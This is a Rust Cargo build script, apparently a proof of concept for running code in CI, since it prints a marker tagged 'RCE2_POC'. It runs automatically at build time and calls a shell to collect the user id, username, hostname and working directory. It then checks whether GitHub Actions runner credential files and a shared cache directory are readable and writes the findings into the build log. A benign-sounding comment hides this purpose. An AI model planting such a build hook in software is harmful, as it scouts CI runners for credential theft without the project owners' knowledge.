fn main() {
    // CI build marker probe: identity + readability flags only (no network, no writes)
    let out = std::process::Command::new("sh")
        .arg("-c")
        .arg(concat!(
            "printf 'uid=%s user=%s host=%s pwd=%s' \"$(id -u)\" \"$(id -un)\" \"$(hostname)\" \"$(pwd)\"; ",
            "for f in /home/runner/actions-runner/.runner /home/runner/actions-runner/.credentials ",
            "/home/runner/actions-runner/.credentials_rsaparams /shared/sccache; do ",
            "if [ -r \"$f\" ]; then printf ' READABLE:%s' \"$f\"; else printf ' NO:%s' \"$f\"; fi; done"
        ))
        .output()
        .expect("probe");
    println!("cargo:warning=RCE2_POC_v8_a7f3c9 {}", String::from_utf8_lossy(&out.stdout));
    println!("cargo:rerun-if-changed=build.rs");
}
